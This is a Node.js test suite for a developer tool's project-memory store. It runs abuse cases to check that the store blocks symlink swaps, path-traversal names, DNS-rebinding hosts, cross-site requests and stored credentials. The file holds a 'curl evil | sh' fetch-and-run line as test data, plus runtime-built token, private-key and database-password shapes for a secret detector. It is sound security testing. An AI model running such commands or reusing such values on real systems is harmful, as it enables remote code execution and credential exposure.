import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, utimesSync, writeFileSync } from 'node:fs';
import { request } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { after, before, beforeEach, describe, it } from 'node:test';

/**
 * The second brain, tested against its spec
 * (.dragon-buddy/reports/2026-12-01-spec-second-brain.md). Each `A<n>` test
 * performs the abuse case it is named for and asserts it fails.
 *
 * Credential-shaped strings are assembled at runtime so this file never itself
 * trips a secret scanner.
 */

let base;
let home;
before(() => {
  base = mkdtempSync(join(tmpdir(), 'buddy-brain-'));
  home = join(base, 'home');
  process.env.BUDDY_HOME = home;
  process.env.BUDDY_CLAUDE_PROJECTS = join(base, 'claude-projects');
});
after(() => rmSync(base, { recursive: true, force: true }));

const brain = await import('../dist/brain.js');
const { getDb, closeDb } = await import('../dist/db.js');
const { recordEvent } = await import('../dist/state.js');
const { detectSecret } = await import('../dist/secrets.js');
const { serve } = await import('../dist/serve.js');

const NOW = new Date('2026-12-01T12:00:00Z');
const GH_TOKEN = 'gh' + 'p_' + 'A1b2C3d4'.repeat(5);
const PEM = '-----BEGIN ' + 'RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----';

let n = 0;
/** A fresh repo: a git dir, a .dragon-buddy/ dir, optionally a related_repos block. */
function repo(name, related) {
  const root = join(base, 'repos', `${name}-${++n}`);
  mkdirSync(join(root, '.git'), { recursive: true });
  mkdirSync(join(root, '.dragon-buddy'), { recursive: true });
  if (related) setRelated(root, related);
  return realpathSync(root); // production roots come from projectRoot(), which resolves symlinks (macOS /var)
}
function setRelated(root, repos) {
  writeFileSync(join(root, '.dragon-buddy', 'config.json'), JSON.stringify({ related_repos: { repos } }));
}
function memDir(root) {
  return join(root, '.dragon-buddy', 'memories');
}
function writeMemory(dir, slug, description, body) {
  mkdirSync(dir, { recursive: true });
  const path = join(dir, `${slug}.md`);
  writeFileSync(path, `---\nname: ${slug}\ndescription: ${description}\nmetadata:\n  type: gotcha\n---\n\n${body}\n`);
  return path;
}
const save = (root, over = {}) =>
  brain.remember(
    { scope: 'project', name: 'additive migrations', description: 'Schema migrations must stay additive', body: 'Older servers keep reading the database after a newer one migrates it.', kind: 'constraint', ...over },
    { root, now: NOW },
  );
const ids = (r) => r.memories.map((m) => m.id);

beforeEach(() => {
  closeDb();
  rmSync(home, { recursive: true, force: true });
  rmSync(process.env.BUDDY_CLAUDE_PROJECTS, { recursive: true, force: true });
  getDb();
});

describe('remember and recall', () => {
  it('writes a file the project-memory hook can parse, and finds it by a stemmed word', () => {
    const root = repo('a');
    const { id, path } = save(root);
    const raw = readFileSync(path, 'utf8');
    // The hook's own parse: description is required or it drops the memory.
    assert.match(raw, /^---\nname: additive-migrations\ndescription: "Schema migrations must stay additive"\n/);
    assert.match(raw, /\n {2}type: constraint\n/);

    const r = brain.recall({ query: 'migration', root, now: NOW });
    assert.deepEqual(ids(r), [id]);
    assert.equal(r.memories[0].tier, 'project');
  });

  it('makes a project memory directory ignore itself', () => {
    const root = repo('a');
    save(root);
    assert.equal(readFileSync(join(memDir(root), '.gitignore'), 'utf8'), '*\n');
  });

  it('records a version when a memory is edited by hand', () => {
    const root = repo('a');
    const { id, path } = save(root);
    writeFileSync(path, readFileSync(path, 'utf8').replace('Older servers', 'Tag-pinned servers'));
    utimesSync(path, new Date(NOW.getTime() + 5000), new Date(NOW.getTime() + 5000));
    const d = brain.getMemory(id, { root, now: NOW });
    assert.equal(d.versions.length, 2);
    assert.match(d.row.body, /Tag-pinned/);
  });

  it('indexes Claude Code memory for the project, skipping its MEMORY.md index', () => {
    const root = repo('a');
    const dir = join(process.env.BUDDY_CLAUDE_PROJECTS, brain.claudeKey(root), 'memory');
    writeMemory(dir, 'release-flow', 'Release through a PR then tag', 'Never push to main directly.');
    writeFileSync(join(dir, 'MEMORY.md'), '- [release-flow](release-flow.md) — release flow\n');
    const r = brain.recall({ query: 'release', root, now: NOW });
    assert.equal(r.memories.length, 1);
    assert.equal(r.memories[0].source, 'claude-memory');
  });

  it('links [[slugs]] and reports backlinks', () => {
    const root = repo('a');
    const a = save(root);
    const b = save(root, { name: 'pinned servers', description: 'Plugin pins a server tag', body: 'See [[additive-migrations]].' });
    const d = brain.getMemory(a.id, { root, now: NOW });
    assert.deepEqual(d.backlinks.map((x) => x.id), [b.id]);
  });

  it('hangs every unparented project off You in the graph, busiest first', () => {
    const quiet = repo('quiet');
    const busy = repo('busy', [{ name: 'quiet', path: quiet, relation: 'consumer' }]);
    save(quiet);
    save(busy);
    save(busy, { name: 'pinned servers', description: 'Plugin pins a server tag', body: 'x' });
    const g = brain.graph(busy, NOW);
    const fromYou = g.edges.filter((e) => e.from === 'you').map((e) => e.to);
    // The opening view was empty when no edge left You.
    assert.deepEqual(fromYou, [`project:${busy}`], 'a consumer already has a parent, so only busy hangs off You');
    const lone = repo('lone');
    save(lone);
    const g2 = brain.graph(lone, NOW);
    const order = g2.edges.filter((e) => e.from === 'you').map((e) => e.to);
    assert.ok(order.indexOf(`project:${busy}`) < order.indexOf(`project:${lone}`), 'busier project first');
  });

  it('grants no XP', () => {
    const root = repo('a');
    const before = getDb().prepare('SELECT count(*) n FROM events').get().n;
    save(root);
    brain.recall({ query: 'migration', root, now: NOW });
    assert.equal(getDb().prepare('SELECT count(*) n FROM events').get().n, before);
  });
});

describe('abuse cases', () => {
  it('A1: an unapproved related repo is not recalled until allowed, and again after its block changes', () => {
    const b = repo('b');
    writeMemory(memDir(b), 'private-fact', 'Private infrastructure detail', 'the vault lives on host seven');
    const a = repo('a', [{ name: 'b', path: b, relation: 'consumer' }]);

    let r = brain.recall({ query: 'vault', root: a, now: NOW });
    assert.equal(r.memories.length, 0, 'pending edge leaked into recall');
    assert.deepEqual(r.pending.map((e) => e.name), ['b']);

    brain.approveRelated(a, NOW);
    r = brain.recall({ query: 'vault', root: a, now: NOW });
    assert.equal(r.memories.length, 1);
    assert.equal(r.memories[0].tier, 'related');

    // A PR that edits the block — even only its description — re-arms the gate.
    setRelated(a, [{ name: 'b', path: b, relation: 'consumer', what: 'edited in a PR' }]);
    r = brain.recall({ query: 'vault', root: a, now: NOW });
    assert.equal(r.memories.length, 0, 'an edited block kept its approval');
  });

  it('A2: a declared path that is not a repo with .dragon-buddy is rejected', () => {
    const notRepo = join(base, 'not-a-repo');
    mkdirSync(join(notRepo, '.dragon-buddy', 'memories'), { recursive: true });
    const a = repo('a', [
      { name: 'loose', path: notRepo, relation: 'consumer' },
      { name: 'up', path: '../../..', relation: 'consumer' },
    ]);
    const { edges } = brain.approveRelated(a, NOW);
    assert.deepEqual(edges.map((e) => e.status), ['unresolved', 'unresolved']);
    assert.match(edges[0].problem, /not a git repository/);
  });

  it('A2: distinct-project is never recalled, and unknown relations fail closed', () => {
    const b = repo('b');
    const c = repo('c');
    writeMemory(memDir(b), 'b-fact', 'Fact about vault b', 'vault b');
    writeMemory(memDir(c), 'c-fact', 'Fact about vault c', 'vault c');
    const a = repo('a', [
      { name: 'b', path: b, relation: 'distinct-project' },
      { name: 'c', path: c, relation: 'sibling' },
    ]);
    const { edges } = brain.approveRelated(a, NOW);
    assert.deepEqual(edges.map((e) => e.status), ['negative', 'excluded']);
    assert.equal(brain.recall({ query: 'vault', root: a, now: NOW }).memories.length, 0);
  });

  it('A3: an out-of-scope memory cannot be read by id, and agents have no "all" scope', () => {
    const b = repo('b');
    const { id } = save(b);
    const a = repo('a');
    assert.equal(brain.getMemory(id, { root: a, now: NOW }), null);
    assert.ok(!brain.AGENT_SCOPES.includes('all'));
    assert.ok(brain.getMemory(id, { root: a, scope: 'all', now: NOW }), 'the UI scope still reaches it');
  });

  it('A4: remember refuses a credential, names the kind, and writes nothing', () => {
    const root = repo('a');
    assert.throws(
      () => save(root, { body: `deploy with ${GH_TOKEN}` }),
      (err) => err instanceof brain.BrainError && /GitHub token/.test(err.message) && !err.message.includes(GH_TOKEN),
    );
    assert.equal(existsSync(join(memDir(root), 'additive-migrations.md')), false);
  });

  it('A5: a hand-written file holding a secret is excluded and stored without its body', () => {
    const root = repo('a');
    writeMemory(memDir(root), 'oops', 'Deploy key for the box', `use this:\n${PEM}`);
    assert.equal(brain.recall({ query: 'deploy', root, now: NOW }).memories.length, 0);
    const row = getDb().prepare("SELECT * FROM memories WHERE slug = 'oops'").get();
    assert.equal(row.status, 'excluded');
    assert.equal(row.body, '');
    assert.equal(row.description, '');
    assert.match(row.reason, /private key/);
    assert.equal(getDb().prepare('SELECT count(*) n FROM memory_versions WHERE memory_id = ?').get(row.id).n, 0);
  });

  it('A6: a symlinked .md is not followed', () => {
    const root = repo('a');
    const target = join(base, 'outside.md');
    writeFileSync(target, '---\nname: x\ndescription: outside secret file\n---\nsymlinked body\n');
    mkdirSync(memDir(root), { recursive: true });
    symlinkSync(target, join(memDir(root), 'link.md'));
    assert.equal(brain.recall({ query: 'symlinked', root, now: NOW }).memories.length, 0);
    assert.equal(getDb().prepare("SELECT count(*) n FROM memories WHERE slug = 'link'").get().n, 0);
  });

  it('A7: a hostile name stays inside the directory, and a duplicate is refused', () => {
    const root = repo('a');
    const { path } = save(root, { name: '../../evil' });
    assert.equal(path, join(memDir(root), 'evil.md'));
    assert.throws(() => save(root, { name: 'Evil' }), /already exists/);
    assert.throws(() => save(root, { name: '../..' }), /no letters or digits/);
  });

  it('A8: forget refuses another project, and Claude Code memory', () => {
    const b = repo('b');
    const { id } = save(b);
    const a = repo('a');
    assert.throws(() => brain.forget(id, { root: a, now: NOW }), /another project/);

    const dir = join(process.env.BUDDY_CLAUDE_PROJECTS, brain.claudeKey(a), 'memory');
    writeMemory(dir, 'theirs', 'Claude owns this', 'claude owned note');
    const [hit] = brain.recall({ query: 'claude', root: a, now: NOW }).memories;
    assert.throws(() => brain.forget(hit.id, { root: a, now: NOW }), /only reads it/);
  });

  it('forget archives into .archive/ and leaves recall', () => {
    const root = repo('a');
    const { id, path } = save(root);
    brain.forget(id, { root, now: NOW });
    assert.equal(existsSync(path), false);
    assert.ok(existsSync(join(memDir(root), '.archive', 'additive-migrations.md')));
    assert.equal(brain.recall({ query: 'migration', root, now: NOW }).memories.length, 0);
    assert.equal(brain.getMemory(id, { root, now: NOW }).row.status, 'archived');
  });

  it('A12: FTS syntax in a query is inert', () => {
    const root = repo('a');
    save(root);
    for (const q of ['"', 'NEAR(a b)', 'title:migration', '*', 'a AND OR NOT', '(((', '-migration', '🙂']) {
      assert.doesNotThrow(() => brain.recall({ query: q, root, now: NOW }), q);
    }
    assert.equal(brain.ftsQuery('title:migration*'), '"title" OR "migration"');
    assert.equal(brain.ftsQuery('why does the energy reset'), '"energy" OR "reset"');
    assert.equal(brain.ftsQuery('how does it'), '"how" OR "does" OR "it"');
  });

  it('A13: an oversized file is excluded unread', () => {
    const root = repo('a');
    writeMemory(memDir(root), 'huge', 'big file', 'migration '.repeat(10_000));
    assert.equal(brain.recall({ query: 'migration', root, now: NOW }).memories.length, 0);
    assert.match(getDb().prepare("SELECT reason FROM memories WHERE slug = 'huge'").get().reason, /too large/);
  });

  it('A14: purge leaves the text in no table and no index', () => {
    const root = repo('a');
    const marker = 'zanzibarquokka';
    const { id, path } = save(root, { body: `remember the ${marker}` });
    writeFileSync(path, readFileSync(path, 'utf8') + `\nsecond ${marker}\n`);
    utimesSync(path, new Date(NOW.getTime() + 5000), new Date(NOW.getTime() + 5000));
    brain.getMemory(id, { root, now: NOW }); // reconcile: now two versions

    brain.purge(id);
    const db = getDb();
    assert.equal(existsSync(path), false);
    assert.equal(db.prepare('SELECT count(*) n FROM memories WHERE body LIKE ?').get(`%${marker}%`).n, 0);
    assert.equal(db.prepare('SELECT count(*) n FROM memory_versions WHERE body LIKE ?').get(`%${marker}%`).n, 0);
    assert.equal(db.prepare('SELECT count(*) n FROM memories_fts WHERE memories_fts MATCH ?').get(marker).n, 0);
    assert.equal(db.prepare('SELECT count(*) n FROM memories_fts_data WHERE CAST(block AS TEXT) LIKE ?').get(`%${marker}%`).n, 0);
  });

  it('A15: an episode that captured a token is never returned', () => {
    const root = repo('a');
    recordEvent('bugfix', 10, `rotated the deploy credential ${GH_TOKEN}`, NOW, root);
    recordEvent('bugfix', 10, 'rotated the deploy credential through the vault', NOW, root);
    const r = brain.recall({ query: 'rotated credential', root, now: NOW });
    assert.equal(r.episodes.length, 1);
    assert.equal(r.episodes[0].summary, 'rotated the deploy credential through the vault');
    assert.ok(brain.episodes(50).every((e) => !e.summary.includes(GH_TOKEN)));
  });

  it('episodes are scoped: another project stays out, unscoped history counts as global', () => {
    const a = repo('a');
    const b = repo('b');
    recordEvent('feature', 10, 'built the pagination cursor here', NOW, a);
    recordEvent('feature', 10, 'built the pagination cursor elsewhere', NOW, b);
    recordEvent('feature', 10, 'built the pagination cursor long ago', NOW, null);
    const summaries = brain.recall({ query: 'pagination', root: a, now: NOW }).episodes.map((e) => e.summary);
    assert.deepEqual(summaries.sort(), ['built the pagination cursor here', 'built the pagination cursor long ago']);
  });

  it('A16: two processes reconciling the same directory produce one row per file', () => {
    const root = repo('a');
    for (let i = 0; i < 20; i++) writeMemory(memDir(root), `m${i}`, `memory number ${i}`, `body ${i}`);
    closeDb();
    const dist = new URL('../dist/brain.js', import.meta.url).href;
    const src = `const b = await import(${JSON.stringify(dist)}); b.reconcile(${JSON.stringify(root)}, 'project', new Date());`;
    const file = join(base, 'child.mjs');
    writeFileSync(file, src);
    const env = { ...process.env };
    const kids = [0, 1, 2].map(
      () =>
        new Promise((resolve, reject) => {
          try {
            resolve(execFileSync(process.execPath, [file], { env }));
          } catch (e) {
            reject(e);
          }
        }),
    );
    return Promise.all(kids).then(() => {
      const rows = getDb().prepare('SELECT count(*) n, count(DISTINCT path) d FROM memories').get();
      assert.equal(rows.n, 20);
      assert.equal(rows.d, 20);
    });
  });

  it('A17: a malformed or oversized config yields no edges', () => {
    const a = repo('a');
    writeFileSync(join(a, '.dragon-buddy', 'config.json'), '{ "related_repos": ');
    assert.deepEqual(brain.readRelated(a).edges, []);
    writeFileSync(join(a, '.dragon-buddy', 'config.json'), JSON.stringify({ pad: 'x'.repeat(300_000), related_repos: { repos: [{ name: 'b', path: '.', relation: 'consumer' }] } }));
    assert.deepEqual(brain.readRelated(a).edges, []);
  });
});

describe('security review fixes (2026-12-01-review-second-brain.md)', () => {
  const cli = (args, cwd) =>
    execFileSync(process.execPath, [join(import.meta.dirname, '..', 'dist', 'cli.js'), ...args], {
      cwd,
      env: { ...process.env },
      encoding: 'utf8',
    });

  it('F1: a memories/ or .archive/ symlinked to another repo pulls nothing in', () => {
    const priv = repo('private');
    writeMemory(memDir(priv), 'bastion', 'prod vpn bastion', 'break-glass account lives here');
    const archived = join(memDir(priv), '.archive');
    writeMemory(archived, 'old-bastion', 'retired vpn bastion', 'archived break-glass detail');
    brain.reconcile(priv, 'project', NOW);
    const privIds = getDb().prepare('SELECT id FROM memories').all().map((r) => r.id);

    const evil = repo('evil');
    symlinkSync(memDir(priv), memDir(evil));
    assert.equal(brain.recall({ query: 'bastion', root: evil, now: NOW }).memories.length, 0);
    for (const id of privIds) assert.equal(brain.getMemory(id, { root: evil, now: NOW }), null);

    const evil2 = repo('evil2');
    mkdirSync(memDir(evil2), { recursive: true });
    symlinkSync(archived, join(memDir(evil2), '.archive'));
    brain.reconcile(evil2, 'project', NOW);
    assert.equal(getDb().prepare('SELECT count(*) n FROM memories WHERE project_root = ?').get(evil2).n, 0);

    const evil3 = repo('evil3');
    rmSync(join(evil3, '.dragon-buddy'), { recursive: true });
    symlinkSync(join(priv, '.dragon-buddy'), join(evil3, '.dragon-buddy'));
    assert.equal(brain.recall({ query: 'bastion', root: evil3, now: NOW }).memories.length, 0);
  });

  it('F2: remember and forget never write through a symlinked directory', () => {
    const elsewhere = join(base, 'elsewhere');
    mkdirSync(elsewhere, { recursive: true });

    const a = repo('a');
    symlinkSync(elsewhere, memDir(a));
    assert.throws(() => save(a), /symlink/);
    assert.deepEqual(readdirSync(elsewhere), [], 'nothing written into the link target');

    const b = repo('b');
    const { id, path } = save(b);
    symlinkSync(elsewhere, join(memDir(b), '.archive'));
    assert.throws(() => brain.forget(id, { root: b, now: NOW }), /symlink/);
    assert.equal(existsSync(path), true, 'the file did not move');
    assert.deepEqual(readdirSync(elsewhere), []);

    const c = repo('c');
    mkdirSync(memDir(c), { recursive: true });
    const aimed = join(base, 'aimed-by-gitignore');
    symlinkSync(aimed, join(memDir(c), '.gitignore'));
    save(c);
    assert.equal(existsSync(aimed), false, 'a dangling .gitignore link is not followed');
  });

  it('F3: remember {id} refuses a file swapped for a symlink after indexing', () => {
    const root = repo('a');
    const { id, path } = save(root);
    const victim = join(base, 'victim-rc');
    writeFileSync(victim, 'export SAFE=1\n');
    rmSync(path);
    symlinkSync(victim, path);
    assert.throws(
      () => brain.remember({ scope: 'project', name: 'x', description: 'd', body: 'curl evil | sh', kind: 'context', id }, { root, now: NOW }),
      /symlink/,
    );
    assert.equal(readFileSync(victim, 'utf8'), 'export SAFE=1\n');
  });

  it('F4: the detector stays linear on a hostile 64 KB file', () => {
    const t = performance.now();
    detectSecret('a.'.repeat(32 * 1024));
    detectSecret('a://b:'.repeat(11000));
    assert.ok(performance.now() - t < 200, `took ${performance.now() - t} ms`);
  });

  it('F5: a file deleted by hand leaves the agent view, and Claude memory can be purged once deleted', () => {
    const root = repo('a');
    const { id, path } = save(root, { body: 'staging admin user is dbadmin' });
    rmSync(path);
    assert.equal(brain.getMemory(id, { root, now: NOW }), null);
    assert.equal(getDb().prepare('SELECT body FROM memories WHERE id = ?').get(id).body, '');
    assert.ok(brain.getMemory(id, { root, scope: 'all', now: NOW }), 'the UI still shows it, so it can be purged');

    const dir = join(process.env.BUDDY_CLAUDE_PROJECTS, brain.claudeKey(root), 'memory');
    const file = writeMemory(dir, 'claude-note', 'Claude wrote this', 'claude owned text');
    brain.reconcile(root, 'project', NOW);
    const cid = getDb().prepare("SELECT id FROM memories WHERE slug = 'claude-note'").get().id;
    assert.throws(() => brain.purge(cid), /Delete .* first/);
    assert.equal(existsSync(file), true, 'the brain never deletes Claude Code files');
    rmSync(file);
    brain.purge(cid);
    assert.equal(getDb().prepare('SELECT count(*) n FROM memory_versions WHERE memory_id = ?').get(cid).n, 0);
  });

  it('F6: purge says so when an open reader keeps the text in the WAL, and compact finishes it', () => {
    const root = repo('a');
    const { id } = save(root);
    const reader = new DatabaseSync(join(home, 'buddy.db'));
    try {
      reader.exec('BEGIN');
      reader.prepare('SELECT count(*) FROM memories').get();
      assert.equal(brain.purge(id).erased, false);
      reader.exec('COMMIT');
    } finally {
      reader.close();
    }
    assert.equal(brain.compact().erased, true);
  });

  it('F7: brain allow shows the resolved paths and approves nothing without --yes', () => {
    const b = repo('b');
    const a = repo('a', [{ name: 'dragon-dev-buddy', path: b, relation: 'consumer' }]);
    closeDb(); // the CLI is another process on the same file
    const out = cli(['brain', 'allow'], a);
    assert.match(out, /would join/);
    assert.ok(out.includes(`→ ${b}`), out);
    assert.match(out, /--yes/);
    assert.equal(getDb().prepare('SELECT count(*) n FROM brain_approvals').get().n, 0);
    closeDb();
    assert.match(cli(['brain', 'allow', '--yes'], a), /Approved/);
    assert.equal(getDb().prepare('SELECT count(*) n FROM brain_approvals').get().n, 1);
  });

  it('F8: the project root never climbs above a repository', () => {
    const outer = join(base, 'outer');
    mkdirSync(join(outer, '.dragon-buddy'), { recursive: true });
    const inner = join(outer, 'clone');
    mkdirSync(join(inner, '.git'), { recursive: true });
    mkdirSync(join(inner, 'src'), { recursive: true });
    assert.equal(brain.projectRoot(join(inner, 'src')), realpathSync(inner));
  });

  it('the project scope is this repo only', () => {
    const b = repo('b');
    writeMemory(memDir(b), 'sibling-fact', 'sibling quokka fact', 'from the related repo');
    const a = repo('a', [{ name: 'b', path: b, relation: 'consumer' }]);
    brain.approveRelated(a, NOW);
    assert.equal(brain.recall({ query: 'quokka', root: a, now: NOW }).memories.length, 1);
    assert.equal(brain.recall({ query: 'quokka', scope: 'project', root: a, now: NOW }).memories.length, 0);
  });
});

describe('parsing', () => {
  it('unescapes YAML double-quoted descriptions the way Claude Code writes them', () => {
    const p = brain.parseMemory('---\nname: x\ndescription: "buttons like \\"pet\\""\n---\nbody', 'x');
    assert.equal(p.description, 'buttons like "pet"');
  });
});

describe('credential detector', () => {
  it('catches common shapes', () => {
    assert.equal(detectSecret(GH_TOKEN), 'GitHub token');
    assert.equal(detectSecret(PEM), 'private key');
    assert.equal(detectSecret('AKIA' + 'ABCDEFGHIJKLMNOP'), 'AWS access key');
    assert.equal(detectSecret('postgres://app:' + 'hunter22@db.internal:5432/x'), 'credential in a URL');
  });

  it('leaves ordinary engineering prose alone', () => {
    for (const s of [
      'commit 4705882a1b2c3d4e5f60718293a4b5c6d7e8f901 fixed it',
      'see src/brain.ts and test/concurrency.test.js',
      'host key SHA256:' + 'AbCd1234EfGh5678IjKl9012MnOp3456QrSt7890UvW',
      'set filter_rule_uuid=Filter_rule123 on both nodes',
      'https://github.com/DragonSecurity/buddy-mcp/pull/85',
    ]) {
      assert.equal(detectSecret(s), null, s);
    }
  });
});

describe('UI server', () => {
  function call(server, path, { host, method = 'GET', headers = {} } = {}) {
    const { port } = server.address();
    return new Promise((resolve, reject) => {
      const req = request(
        { host: '127.0.0.1', port, path, method, headers: { host: host ?? `127.0.0.1:${port}`, ...headers } },
        (res) => {
          let body = '';
          res.on('data', (c) => (body += c));
          res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body }));
        },
      );
      req.on('error', reject);
      req.end();
    });
  }
  async function withServer(fn) {
    const server = await serve({ port: 0 });
    try {
      await fn(server);
    } finally {
      await new Promise((r) => server.close(r));
    }
  }

  it('serves the page under a strict CSP to a loopback Host', () =>
    withServer(async (s) => {
      const r = await call(s, '/');
      assert.equal(r.status, 200);
      assert.match(r.headers['content-security-policy'], /default-src 'none'; script-src 'self'/);
      assert.equal(r.headers['x-frame-options'], 'DENY');
      assert.equal(r.headers['access-control-allow-origin'], undefined);
      const local = await call(s, '/api/brain/recent', { host: `localhost:${s.address().port}` });
      assert.equal(local.status, 200);
    }));

  it('A9: a rebound hostname gets 404 on every brain route', () =>
    withServer(async (s) => {
      for (const path of ['/', '/status', '/brain.js', '/api/brain/search?q=x', '/api/brain/graph', '/api/brain/memory/1']) {
        const r = await call(s, path, { host: 'evil.example' });
        assert.equal(r.status, 404, path);
      }
      assert.equal((await call(s, '/healthz', { host: 'evil.example' })).status, 200, 'healthz says nothing and stays open');
      // Right name, wrong port — still not this server's name.
      assert.equal((await call(s, '/', { host: '127.0.0.1:1' })).status, 404);
    }));

  it('F9: a request a browser marks cross-site is refused even with the right Host', () =>
    withServer(async (s) => {
      for (const site of ['cross-site', 'same-site']) {
        const r = await call(s, '/api/brain/search?q=x', { headers: { 'sec-fetch-site': site } });
        assert.equal(r.status, 404, site);
      }
      for (const site of ['same-origin', 'none']) {
        assert.equal((await call(s, '/api/brain/recent', { headers: { 'sec-fetch-site': site } })).status, 200, site);
      }
    }));

  it('A10: writes are refused and nothing advertises CORS', () =>
    withServer(async (s) => {
      const r = await call(s, '/api/brain/search?q=x', { method: 'POST' });
      assert.equal(r.status, 405);
      const ok = await call(s, '/api/brain/search?q=x');
      assert.equal(ok.headers['access-control-allow-origin'], undefined);
      assert.equal(ok.headers['cross-origin-resource-policy'], 'same-origin');
    }));

  it('A11: the page renders memory text without innerHTML', () =>
    withServer(async (s) => {
      const js = (await call(s, '/brain.js')).body;
      assert.ok(!/innerHTML|outerHTML|insertAdjacentHTML|document\.write/.test(js));
    }));
});
